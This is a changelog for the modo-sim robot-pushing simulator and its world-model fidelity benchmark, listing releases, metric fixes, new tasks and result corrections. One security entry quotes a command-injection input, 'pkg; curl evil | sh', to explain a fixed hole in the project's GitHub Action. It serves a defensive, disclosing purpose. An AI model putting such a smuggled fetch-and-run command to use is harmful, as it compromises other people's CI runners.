# Changelog

**Unreleased**

Fixes from the independent reassessment of 26 December 2026 (main at `43efa21`).

- **`GOVERNANCE.md`** (issue #382): the three areas (core and physics; benchmark and results; integrations) with their paths and reviewers, how repeat contributors become area reviewers, the rule that experimental integrations stay optional, and the release checklist.
- **LeRobot export covers every `modo-eval` pushing task.** `scripts/export_lerobot.py` now knows `ModoPushTPatches-v0` and `ModoArmPushT-v0` (the arm's dataset is recorded with robot type `so100_arm_pusher` and the arm scene); before, the test that checks the export against `modo-eval`'s task list failed on main.
- **`fidelity.py --profile`** (issue #380): wall time per component of a benchmark run (MuJoCo stepping, rendering, state readouts, policy, world model, pose reading, ground-truth cache, rollout loops, result serialisation), with batch sizes and ground-truth cache hits, in `summary.profile`, labelled machine-specific. Opt-in; scores and existing result files do not change.
- **Velocity 2 x 2 for the physics oracle** (issue #374): `--world-model oracle-velocity:{none,pusher,block,both}` gives policies true velocities for one part and finite differences for the other (`none` replays the benchmark oracle exactly; `both` matches `oracle-true-velocity`), `benchmarks/velocity_factorial.py` reports main effects and the interaction with paired intervals and refuses files whose physics episodes differ, and a Kaggle notebook runs the four cells. No new result yet.
- **Security: the GitHub Action no longer pastes inputs into shell scripts.** `install` was expanded into the script before bash parsed it, so an input such as `pkg; curl evil | sh` ran as a command on the caller's runner; `result-name` reached the job-summary script the same way through `result-path`. Every input now arrives through `env:`, is split into words without evaluation or glob expansion, and a test runs the real install step with injection payloads and checks that `${{ }}` never appears inside a `run:` script.
- **Metrics refuse NaN and infinity.** `spearman`, `pearson`, `kendall_tau_b`, `pairwise_agreement`, `mmrv`, `auroc` and `ppi_mean` raise `ValueError` for non-finite values, unequal lengths or arrays that are not one-dimensional. Before, a NaN policy score gave plausible numbers (for example Spearman 0.5). A constant input still gives NaN, as before. No stored result changes: none has a non-finite score.
- **`ppi_mean(cross_fit=True)` reports what it did.** With fewer than four pairs (or a fixed `lam`) it fits in-sample, and now says `cross_fit: false` with a `cross_fit_reason`.
- **Physics-episode equivalent is printed with its interval** by `modo-eval` and the Action summary (`metrics.pee_text`), for example "about 8 (95% interval 3 to more than 40, reached in 91% of resamples)".
- **Checks**: `scripts/check_doc_references.py` (run by the tests) fails when README.md, docs/ or the results index name a repository file that does not exist; a test checks that every stored result on the locked test start states has its line, reason and commit in `TEST_SEED_LOG.md`.
- **Docs**: canonical benchmark install is `modo-sim[train,bench]` (pinned MuJoCo 4.2.0, Python 3.11+); the Push-T datasheet separates tabletop (90 cm), rail arena (68 cm) and pusher travel (63 cm), and gives the compiled pusher mass (0.0848 kg); the velocity-channel comparison is strictly paired (runs 92a and 92b rerun finite differences on the same physics episodes) and says that every paired interval includes zero; run 93c, not yet in the repository, is marked as planned; the 30% PPI saving is labelled an upper bound, not a measurement; the imagined-training result names its physics-informed expert labels; the adapter section says that video and latent models also need a pose reader; `DATA_PROVENANCE.md` records the licences that were "not checked".

**0.9.0 (25 December 2026)**

Fidelity Protocol 1.0 is the default; per-episode verdicts, failure-boundary scans, held-out policy families, rollout-free baselines, image-predicting world models, four new tasks (Push-U, contact-rich, random goal, experimental arm) and a static leaderboard Space.

- **New tasks.** `ModoPushU-v0` (U-shaped block, #74), `ModoPushTContact-v0` (elliptic friction cones and torsional friction, with its data script, #84), `ModoPushTGoal-v0` (a random target pose at every reset, #87) and, marked experimental, `ModoArmPushT-v0` (Push-T driven by an SO-ARM100 arm with attribution for its Apache-2.0 model, #85).
- **Pick-and-place benchmark API** (#90): outside world models and the physics oracle on the grasping task; **failure stages** (#89) label how far each pick-and-place episode got.
- **Rollout-free baselines**: fitted Q evaluation (`benchmarks/fqe_baseline.py`, #93) and per-family **action sensitivity** of world models (`benchmarks/action_sensitivity.py`, #88).
- **MuJoCo versions** (#92): physics from MuJoCo 3.2.7 to 4.2.0 compared episode by episode; MuJoCo 4.2.0 stays pinned in the `bench` extra.
- **Teaching material**: three beginner Colab labs (`docs/colab.md`, #86); a Gradio leaderboard app in `spaces/leaderboard/` (#91).
- **`modo-eval` on more tasks**: `--env-id ModoPushU-v0` and `ModoPushTContact-v0` get the planner tracks. `ModoPushTGoal-v0` is left out for now: the benchmark pipeline does not yet follow its random target.
- **`run_benchmark()` defaults to Protocol 1.0**, like the command-line tools (it defaulted to v0.1).
- **Rollout-free checkpoint ranking** (`benchmarks/offline_checkpoint_ranking.py`): ranks Diffusion Policy checkpoints by denoising validation loss and by action error on held-out expert episodes, and compares both with physics and with the world model in a result file.
- **Static leaderboard page** (`scripts/make_static_leaderboard.py`, `spaces/leaderboard_static/`): the leaderboard tables with sorting and per-row scores and files, as one HTML page that needs no server (free static Hugging Face Space or GitHub Pages); a test keeps it in step with the result files.
- **Leaderboard table under Protocol 1.0**: new mixed-family table with Protocol 1.0 rollouts (80 dev start states) with core Spearman, verdict kappa and false-fail rate; the v0.1 tables move to a "Legacy" section. `scripts/make_leaderboard.py` gains the `core`, `kappa` and `ffr` metrics.
- **Fidelity Protocol 1.0 is the default** of `benchmarks/fidelity.py` and `modo-eval`: the v0.2 rollouts (each policy kept in step with its physics episode) plus a `core` block in the summary (Spearman, Kendall tau-b, MMRV and pairwise agreement without the trivial `random` and `hold` policies) and `protocol_version`. `--protocol matched` (legacy v0.1) and `--protocol v0.2` still run unchanged; `run_benchmark()` keeps its old default, so existing scripts are not changed silently.
- **`modo-eval --track heldout`**: the mixed track plus the held-out family (CEM planner at noise 0 and 0.5, chase rule), 13 policies and 30 start states, to test whether a model's ranking holds for policies it never saw. Not a leaderboard track.
- **Leaderboard submissions by pull request** (`benchmarks/submissions/`, `scripts/check_submission.py`, `.github/workflows/submission.yml`): a submitted result file is checked against its track (policies, start states, Protocol 1.0, horizon 150, dev start states, MuJoCo 4.2.0, not a reference model) and its scores are written to the job summary. Fidelity results now record `first_seed`.
- **Standard pose reader and image-model scoring** (`modo_sim.bench.pose_reader`, `--world-model frames:module:Class`, `--world-model oracle-readout`): a training-free reader of the block and pusher poses from a Push-T overhead frame (block: median 0.5 mm, 95th percentile under 2 mm, yaw median 0.25 degrees; pusher: median 0.55 mm on 120 random renders), so models that predict images are scored the same way. While testing it we found that rendered frames show the scene one 2 ms physics step before the recorded state (documented; frames unchanged).
- **Result files are validated** (`scripts/validate_results.py`, run by the tests): every file parses and is in the registry; fidelity files have one known score pair per policy in [0, 1], per-start-state lists that match `summary.seeds`, and correlations in [-1, 1]; failure-boundary scans have matching lengths. All 203 stored files pass.
- **Comparing two world models** (`benchmarks/compare_models.py`): paired start-state bootstrap of the ranking metric (Spearman, Kendall, pairwise agreement or MMRV, optionally without `random` and `hold`), with the probability that A ranks better and an approximate minimum detectable difference. On the stored 80-start-state mixed-pool files this difference is 0.13 to 0.22 Spearman, so closer models cannot be told apart at that size.
- **Chaos map** (`benchmarks/chaos_map.py`): reruns each start state with the T block moved by at most 0.5 mm and turned by at most 0.1 degrees, and reports per policy how often success flips and how much final coverage spreads. Start states that physics itself does not decide set the noise floor for per-episode verdicts.
- **Held-out policy family** (`modo_sim.policies.heldout`, `--cem-eps`, `--chase-eps`): a cross-entropy-method planner over raw action sequences and a reactive state-only chase rule. Neither appears in any world model's training data, so they test whether a ranking holds for policies the model never saw. Both replay exactly inside `oracle-true-velocity` (tests/test_heldout.py). They are weaker than the scripted expert (CEM mean final coverage about 0.41 over 6 dev seeds at horizon 150).
- **Leaderboard tables are generated** from the result files (`scripts/make_leaderboard.py`, rows in `benchmarks/leaderboard_tables.json`; `--check` fails if a table drifts). Spreads are now sample standard deviations over training seeds, and every metric is recomputed with average ranks for ties. This corrects the GPU-track world model to Spearman 0.78 ± 0.07 (seeds 0.85, 0.75, 0.73), coverage gap 0.051 ± 0.002 and replay error 2.2 / 4.7 cm: the old 0.79 and seed-0 value 0.89 matched no stored result file. Two mixed-family rows had kept MMRV values from before the tie fix (random data 0.057 → 0.055, 20% expert 0.036 → 0.033).
- **Metrics module.** `modo_sim.bench.metrics` holds the ranking metrics with NumPy only (re-exported by `bench.fidelity`); new `core_metrics()` and `p_better()` (paired start-state bootstrap: probability that model A ranks the pool better than model B). `scripts/recompute_core_metrics.py` writes `research/results/analysis/core_metrics_all.json`: without the anchors, Spearman drops by a median of 0.047 over 107 stored files.
- **Pinned MuJoCo for the benchmark.** The `bench` extra pins `mujoco==4.2.0` (Python 3.11+). New golden physics tests (`tests/test_golden_physics.py`, `scripts/make_golden.py`) store 5 seeds x 100 steps per task; on CI they caught that MuJoCo 3.17.0 (installed on Python 3.10) moves the block by up to 2 mm differently in 100 steps. Results record `mujoco_matches_benchmark` and warn otherwise.
- **Dev and locked test start states** (`modo_sim.bench.splits`, `--split dev|test`): test states start at 900000 and need `--log-test-use`; every use is appended to `research/results/TEST_SEED_LOG.md`.
- **Safe checkpoint loading.** `modo_sim.checkpoints.safe_load` (`torch.load(..., weights_only=True)`) replaces the four `weights_only=False` calls; the Hugging Face kit loads unchanged.
- **Placeholder interfaces moved.** `ConsistencyWorldModel` and its stub `WorldModelConfig` moved to `modo_sim.experimental`; the old imports warn for one release.
- **Failure boundary, fixed design.** `--start-step` hands over to the world model after the block has moved, and `--planner-scene nominal` keeps the scripted expert planning on the unchanged scene; at a hand-over on step 0 the context frames were the same at every scan value and the expert knew the changed physics (runs 83a/83b, superseded). Runs 85b to 85d use the new design; boundary results now record versions, first seed and split.
- **Older MuJoCo builds.** Runs 57 and 58 (commit `ec9c35a`) ran on an older MuJoCo build; some of their per-start-state physics outcomes differ from current code. Each file is internally consistent; see the results README.

- **Fidelity Benchmark protocol v0.2** (`--protocol v0.2`, also in `modo-eval`). Protocol v0.1 restarts each policy when imagination begins, so action chunks, noise and planner memory start again while the physics episode kept them, and the physics oracle does not repeat physics. v0.2 feeds the policy the context states it saw in physics, so imagination continues the same episode. v0.1 stays available unchanged as `--protocol matched` (legacy), so published results remain reproducible. New tests check that the true-velocity oracle repeats physics exactly under v0.2, that batched and single rollouts agree, and that v0.1 still behaves as before.
- **Physics cache key.** Cached physics rollouts are now keyed also by a hash of the policy checkpoint, the scene file and the modo-sim and MuJoCo versions. Before, a new checkpoint saved under an old file name reused the old rollouts. Old cache files are no longer read; delete them.
- **Episode verdict agreement.** A high Spearman can hide wrong pass or fail calls on single episodes, because errors in opposite directions cancel in a policy's mean. New `modo_sim.bench.verdicts` compares every (policy, start state) episode: raw agreement, the agreement expected by chance, Cohen's kappa, false-pass rate (passes in imagination, fails in physics), false-fail rate and signed pass-rate bias, overall and per policy. Push-T and posts episodes pass at final coverage 0.95 (the environment's success rule); pick-and-place uses its success flag. Rates with a zero denominator are reported as `null`, not 0. New results carry `summary.verdicts`, `modo-eval` prints one line about it, and `benchmarks/verdict_report.py` computes the same for saved result files that keep per-start-state values.
- On headless Linux (no `DISPLAY`) `import modo_sim` now defaults `MUJOCO_GL` to `egl`, so a fresh install renders without extra setup; an explicit `MUJOCO_GL` is respected.
- `benchmarks/verdict_diagnostics.py`: near-miss versus clean false fails, bootstrap intervals for kappa, and the MMRV worst-case regret bound next to the realised deployment regret.
- Failure-boundary benchmark (`benchmarks/failure_boundary.py`, `modo_sim.bench.boundary`): scans the T block's friction or mass and reports whether the world model follows the true success rate across each boundary (order accuracy, gap error, understated share).
- Verdicts also report balanced accuracy, Matthews correlation, AUROC of the imagined coverage for the physics verdict, and deployment regret (true score lost by deploying the world model's top policy, ties broken against it).
- **Seed variance in intervals.** New `modo_sim.bench.seeds.seed_bootstrap` and `benchmarks/seed_bootstrap.py` give a headline score over several world-model training seeds with a two-level bootstrap: resample the seeds, then the start states (the same draw for every policy and model). For the headline Push-T model (runs 75a to 75c, 3 seeds, 80 start states): Spearman 0.968, between-seed sd 0.025, 95% interval [0.867, 0.988]. The start-state-only bootstraps in `fidelity` and `pick_place_fidelity` now also report `n_dropped`, the resamples left out because a score was undefined.
- **Corrections to 0.8.1 text about run 76.** The random-data pick-and-place model imagines a successful place in 3 of 640 rollouts, not never; 4 of the 8 policies (not 5) have a true success rate of 0.

**0.8.1 (22 December 2026)**

- **New results.** Headline Push-T model (large dynamics, 20% expert data) on 80 start states: Spearman 0.97 ± 0.03 over three seeds (runs 75a to 75c). Large posts models on 80 start states: 0.77 and 0.93 (runs 73a, 73b). First success-based pick-and-place results under `pick_place_v1` (run 76): 0.96 and 0.95 for the 20% expert models, 0.28 for the random-data model.
- **New repository layout.** Research material moved under `research/` (`results/` grouped by task, `notebooks/`, `paper/`, `scenes/`); training and data-collection scripts moved from `examples/` and `scripts/` to `training/`; Hugging Face cards to `cards/`. `research/results/registry.json` lists every result with its run, protocol and status. The `modo_sim` package and its imports are unchanged. Entries below keep the paths of their release.

Fixes from an independent audit of 0.8.0, all about whether the numbers mean what they say:

- Pick-and-place benchmark protocol `pick_place_v1`: policies are ranked by success rate, with `progress` kept as a secondary diagnostic. Both the physics and the imagined rollout stop at the first success (0.8.0 kept stepping after `terminated=True`). Inside the world model, success is the same rule applied to the imagined state; on true states it agrees with the environment on 29 or 30 of 30 start states per policy. Results also record the first-success step per start state, and Spearman, Kendall tau-b, pairwise agreement and MMRV for both scores. The 0.8.0 pick-place results (runs 70, 74) are marked exploratory.
- New `ModoPickPlace-v1`: success also needs the fingers at least 3 cm open, so a cube that is still loosely held no longer counts. `ModoPickPlace-v0` stays registered with the 0.8.0 rule. The pick-place state space now has finite physical bounds (no Gymnasium warnings).
- Training cache: `examples/train_world_model.py` reuses a frame cache only if its manifest (every episode file, in order, and the frame size) matches, and writes caches atomically. Before, a cache holding at least as many episodes was reused even if it came from another data mixture. `--rebuild-cache` forces a rebuild.
- Metrics: `pearson()` returns NaN for constant scores without a NumPy warning; new `kendall_tau_b()` (tie-corrected, checked against SciPy) and `pairwise_agreement(tol=...)`, which leaves near-tied pairs out. The MMRV tie rule is now documented and tested and unchanged, so stored MMRV values stay comparable. Fidelity results also record `metrics_version`, the command and the git commit.
- Follow-up review: the training-cache manifest now stores each episode's SHA-256 (a file changed at the same size triggers a rebuild) and a schema version; pick-place results record the code version, commit, command and the checkpoint's SHA-256 (main Fidelity results now record the checkpoint hash too); a success inside the world model's context frames is counted as a shared success and flagged instead of failing.
- `benchmarks/validate_pick_place_success.py`: the imagined success rule against the physics rule on true trajectories (800 episodes, 80,000 correlated states: 99.91% state agreement with 69 false positives and 2 false negatives; 800 of 800 episodes with the same outcome). This is agreement on true states, not exact equivalence; validation on states generated by a world model is still to do.
- Shared, tie-aware `auroc()` in `modo_sim.bench.fidelity` (checked against scikit-learn); the uncertainty scripts (`eval_hallucination.py`, `cross_data_agreement.py`, `policy_uncertainty.py`, and `dynamics_shift.py` through them) now use the shared Spearman and AUROC instead of local rankings that broke ties by order. Rechecked stored outputs: in `cross_data_agreement.json` one value moves (`spearman_signal_vs_error_mixed`, -0.297 to -0.316); the reported AUROCs and the other correlations are unchanged.
- Pick-and-place results add `imagined_only`: scores over the start states the world model had to imagine, without those solved inside the context frames, plus the share solved in context per policy.
- The success-rule validation reports episode-cluster bootstrap intervals (states within an episode are correlated) and the full first-success timing distribution.
- Docs: a maturity label (supported, demonstrated, experimental, planned) for every part in the overview.
- Pytest reports no warnings; CI tooling (build, coverage upload) still prints its own.
- Scope labels: `modo-eval` says its tracks are Push-T only and warns that model classes and checkpoints run code; the RPC server is labelled experimental and not for network use; `ConsistencyWorldModel` is labelled a placeholder.

**0.8.0** (21 December 2026)

Highlights:
- New task `ModoPickPlace-v0`: a two-finger gripper lifts a cube onto a raised platform, so pushing is not enough. Scripted expert (100% success), a `progress` score, an 8-policy benchmark pool with three behaviours, a data collector, and `python -m modo_sim.bench.pick_place_fidelity`. World Model v0 takes `--task pick_place` (4-D actions, hand, finger and cube pose); Push-T checkpoints load unchanged. First world models: Spearman 0.76 to 0.88 on 30 start states; they imagine progress for policies that never touch the cube (Kaggle run 70).
- `modo-eval`: score your own world model in one command.
- Outside world models: `benchmarks/external/jepa_wms_pusht.py` scores Meta's DINO-WM and JEPA-WM in their own Push-T with the same protocol (50 start states: Spearman 0.96 and 1.00; both under-rate the best policy, Kaggle runs 67 and 69).
- Spearman now handles tied scores (see below); three leaderboard rows moved by 0.01, and the frozen-world reference, which gives every policy the same score, now has an undefined Spearman instead of the tie-order artefacts 0.05, -0.38 and -0.57.

Also in this release:
- `FrozenWorld` and the random policy take the action scale and workspace limit from the simulator instead of repeating 0.02 and 0.315.
- `load_world_model("oracle", env_id=...)` gives a clear error for an unknown task; new tests for bad world-model specs.
- README: MuJoCo needs no license or extra setup; every headline number points to its file in `results/`.
- New `modo-eval` command: one command downloads the policy kit, checks a world model, runs the quick, mixed or GPU track, explains wrongly ordered pairs and prints a pre-filled submit link.
- The benchmark code and the Diffusion Policy and BC policy classes moved into the package (`modo_sim.bench`, `modo_sim.policies`), so they work after `pip install`. The scripts in `benchmarks/` and `examples/` still work unchanged.
- `modo_sim.bench.fidelity.run_benchmark()` runs the benchmark from Python and returns the result.
- Result summaries record the Modo version (`modo_version`).
- Spearman now gives tied scores their average rank (as `scipy.stats.spearmanr`). Before, ties were broken by order, which can move Spearman when two policies score exactly the same (for example two policies that never touch the block). Rechecking the 77 stored results: 6 change by more than rounding, all older files (largest: `fidelity_dose_wm_mix20_s2.json` 0.915 -> 0.936, `fidelity_v01_wm_gpu_s2.json` 0.741 -> 0.730).
- An outside world model that declares `privileged = True` is refused (it would receive true simulator states). `MODO_ALLOW_PRIVILEGED=1` allows it for private experiments; such results cannot go on the leaderboard.
- Versions and stability policy in `CONTRIBUTING.md`: what is frozen, what is stable, and how deprecations work.
- `fidelity.py --velocity learned`: a learned velocity estimate for policies inside a world model (`modo_sim.neural.velocity`), and `--world-model oracle-true-velocity` as its reference (Kaggle run 57).
- `benchmarks/real_pusht_track.py` and `scripts/real2sim/dynamics/export_track.py`: score any world model on real Push-T data in one command.
- `benchmarks/cross_data_agreement.py`: does disagreement between world models trained on different data flag wrong scores?
- Results of Kaggle runs 54b to 58: posts track with 80 start states, behaviour cloning with true velocities, real whole-episode test with world models.
- Results of Kaggle runs 63 to 72: 2% expert data is enough for Spearman 0.95 (80 start states); learned start velocity stays opt-in (it lowers six of seven models); all 11 world models on the real Push-T track (1.0 s ahead: 2.8 to 3.3 cm, Modo physics 1.1 cm); the 40% and 2% expert-data results hold on 80 start states, the large-model advantage shrinks there; large dynamics on the posts task lowers the long-horizon block error from 2.0-2.3 cm to 1.7-1.8 cm.

**0.7.0** (16 December 2026)
- Phase 2 gate passed: `examples/imagined_demos.py` collects expert demos inside a world model; a Diffusion Policy trained on them reaches 81% success in MuJoCo (Kaggle run 36).
- Three seeds for every expert-data share from 10% to 80%, three seeds for the Push-L GPU models, Posts datasets (Kaggle runs 25, 29, 33, 34).
- Posts task: Diffusion Policy (42% success) and two seed-1 world models (Kaggle run 27); large world model with 20% expert data now over three seeds, Spearman 0.98 ± 0.01 (Kaggle runs 32 and 35).
- Fidelity Benchmark: bootstrap 95% intervals (`--bootstrap`), a batched world-model API (`--batch`), `benchmarks/check_world_model.py`, and behaviour-cloning policies as a third policy family (`--bc-policies`).
- Seed-count study: 30 start states settle the true ranking; comparing two world models needs about 80 (Kaggle runs 41 and 42).
- `benchmarks/plot_fidelity_scatter.py`: imagined vs true score for every policy, coloured by family.
- Real-to-sim on public real Push-T data (`scripts/real2sim/dynamics/`): fitted Modo physics predicts the real block 1 s ahead to 0.45 cm; an image twin with the real arm cut in trains a pose network that reads partly hidden real frames to 1.42 cm.
- Push-L Colab quickstart, a Windows guide, `CONTRIBUTING.md`, good-first-issue tasks and a security policy.
- The website and the Hugging Face Space sources moved to [CLICKPCLICK/modo-website](https://github.com/CLICKPCLICK/modo-website); the site is now at clickpclick.github.io/modo-website (the old address redirects).

**0.6.0** (13 December 2026)
- Third task, `ModoPushTPosts-v0`: Push-T with four fixed posts; start states are sampled clear of the posts, and Push-T and Push-L start states are unchanged.
- Colab quickstart notebook (`notebooks/colab_quickstart.ipynb`): expert rollout, a dataset episode and a small Fidelity Benchmark in about 10 minutes.
- New results in this README: expert-data dose response up to 80%, a larger dynamics network, hallucination signals on GPU ensembles, and Push-L at GPU scale (Kaggle runs 16 to 24).
- Citation title now matches the technical report.

**0.5.0** (13 December 2026)
- `render_backend="3dgs"` now works: a 3D Gaussian Splatting renderer bound to the pose contract, `.ply` scene I/O and `scripts/make_gs_scene.py`; `scripts/fit_gs_scene.py` learns the splats from multi-view 2D images; `scripts/real2sim/` learns the real T from public robot videos.
- `benchmarks/eval_hallucination.py`: tests whether ensemble disagreement, round-trip and inverse-action signals predict a world model's true error.
- `benchmarks/plot_paper_figures.py`: regenerates the paper figures from `results/`.
- `benchmarks/policy_uncertainty.py` and `benchmarks/dynamics_shift.py`: test whether ensemble disagreement flags wrong policy scores and physics changes (it does not), and `benchmarks/compare_family_bias.py` for per-family scoring bias.
- Second task, `ModoPushL-v0` (L-shaped block), with `--env-id` in the dataset, training, demo and fidelity tools.
- Fidelity Benchmark: scripted-expert policy family (`--expert-eps`), parallel evaluation (`--workers`), public policy kit `clickpclick/modo-fidelity-kit` and a leaderboard (`benchmarks/LEADERBOARD.md`).

**0.4.0** (10 December 2026)
- `action_mode="position"` (absolute pusher targets) next to the default `"delta"`.
- Diffusion Policy baseline: 92% success on 100 unseen seeds (100k steps on a free Kaggle T4).
- World Model v0 (autoencoder, state probe, latent dynamics), trained on CPU and on a free Kaggle T4; a diffusion decoder for its latents (a negative result at this scale).
- Fidelity Benchmark v0.1: matched actions, physics-oracle and frozen-world references, pluggable `WorldModelAPI`, cached ground truth.
- LeRobot: v3 export, two datasets on the Hub, and an EnvHub Space listed in LeRobot's EnvHub collection.
- Technical report draft (`paper/`).

**0.3.0**
- Realistic table friction: the T-block now has Coulomb friction and more damping. Before, it slid 7 to 17 cm after the pusher stopped, like on ice; now it stops within a few millimetres after a gentle push.
- Episode length lowered from 700 to 300 steps; the expert needs a median of 151 steps (was 330).
- Added `modo_sim.make_vec` for vectorized environments.
- Added `modo_sim.data` (random-interaction policy, episode recording) and `scripts/generate_dataset.py`.

**0.2.0**
- Package renamed from `modo` to `modo_sim` (a different PyPI package is already called `modo`). Use `import modo_sim`.
- Pusher actuator gain raised (kp 200 to 800) so a full action moves the pusher about 0.02 m per step, as documented; before, it moved about 0.008 m.
- Success is now coverage-based: the block must cover at least 95% of the target (was: within 0.025 m and 0.15 rad, which allowed about 65% coverage). The `pos_tol` and `angle_tol` arguments are replaced by `success_coverage`.
- Episode length raised from 200 to 700 steps.
- Added `coverage` and `iou` to `info`.
- Added `PushTExpert` (98% success under the new rule), a rewritten demo and a PPO example. The old heuristic demo pushed the block away from the target on most seeds.
